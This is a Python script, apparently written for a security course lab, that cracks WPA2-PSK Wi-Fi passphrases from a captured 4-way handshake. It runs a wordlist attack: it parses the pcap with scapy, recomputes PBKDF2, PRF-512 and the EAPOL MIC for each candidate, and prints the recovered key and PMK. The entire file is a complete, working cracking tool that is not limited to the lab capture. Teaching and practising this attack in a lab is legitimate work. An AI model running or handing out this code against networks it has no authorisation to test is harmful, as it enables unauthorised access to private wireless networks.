#!/usr/bin/env python3
"""
crack_psk.py - a no-external-tools fallback cracker for the module 03 lab.

It performs exactly the computation aircrack-ng/hashcat perform against a WPA2-PSK
4-way handshake: for each candidate passphrase it derives the PMK (PBKDF2), the PTK
(PRF-512), the KCK, and the EAPOL MIC of message 2, and compares that MIC to the one
captured. A match reveals the passphrase. Use it to understand the attack, or when
aircrack-ng/hashcat are not installed.

Only dependency (same as the lab generator): scapy==2.6.1

Usage:
    python3 crack_psk.py ../lab/handshake-lab.pcap ../lab/wordlist.txt
"""
import sys, struct, hmac, hashlib
from scapy.all import rdpcap, Dot11, Dot11Beacon, Dot11Elt, EAPOL

MIC_OFF = 81  # offset of the 16-byte Key MIC inside the 802.1X EAPOL frame


def prf512(pmk, A, B):
    R, i = b"", 0
    while len(R) < 64:
        R += hmac.new(pmk, A + b"\x00" + B + bytes([i]), hashlib.sha1).digest()
        i += 1
    return R[:64]


def derive_kck(pmk, aa, spa, anonce, snonce):
    B = min(aa, spa) + max(aa, spa) + min(anonce, snonce) + max(anonce, snonce)
    return prf512(pmk, b"Pairwise key expansion", B)[:16]


def mac2b(m):
    return bytes.fromhex(m.replace(":", ""))


def main():
    pcap, wl = sys.argv[1], sys.argv[2]
    pkts = rdpcap(pcap)

    ssid = None
    anonce = snonce = None
    aa = spa = None
    m2 = None

    for p in pkts:
        if p.haslayer(Dot11Beacon) and ssid is None:
            el = p.getlayer(Dot11Elt)
            while el is not None:
                if el.ID == 0:
                    ssid = bytes(el.info)
                    break
                el = el.payload.getlayer(Dot11Elt)
        if p.haslayer(EAPOL) and p.haslayer(Dot11):
            b = bytes(p[EAPOL])
            if len(b) < 97 or b[0] != 0x02 or b[1] != 0x03:
                continue
            key_info = struct.unpack(">H", b[5:7])[0]
            nonce = b[17:49]
            d = p[Dot11]
            if not (key_info & 0x0100):          # no MIC -> message 1 (from AP)
                anonce, aa, spa = nonce, mac2b(d.addr2), mac2b(d.addr1)
            elif snonce is None:                 # first MIC frame -> message 2 (from STA)
                snonce, m2 = nonce, b
                aa, spa = mac2b(d.addr1), mac2b(d.addr2)

    if not (ssid and anonce and snonce and m2):
        print("[-] could not find a full M1+M2 pair in", pcap)
        sys.exit(2)

    print(f"[*] SSID={ssid.decode()}  AA={aa.hex()}  SPA={spa.hex()}")
    m2_zeroed = m2[:MIC_OFF] + b"\x00" * 16 + m2[MIC_OFF + 16:]
    target = m2[MIC_OFF:MIC_OFF + 16]

    with open(wl, "rb") as f:
        for line in f:
            pw = line.strip()
            if not pw:
                continue
            pmk = hashlib.pbkdf2_hmac("sha1", pw, ssid, 4096, 32)
            kck = derive_kck(pmk, aa, spa, anonce, snonce)
            mic = hmac.new(kck, m2_zeroed, hashlib.sha1).digest()[:16]
            if mic == target:
                print(f"[+] KEY FOUND: {pw.decode()}")
                print(f"[+] PMK (Master Key) = {pmk.hex()}")
                sys.exit(0)

    print("[-] passphrase not in wordlist")
    sys.exit(1)


if __name__ == "__main__":
    main()
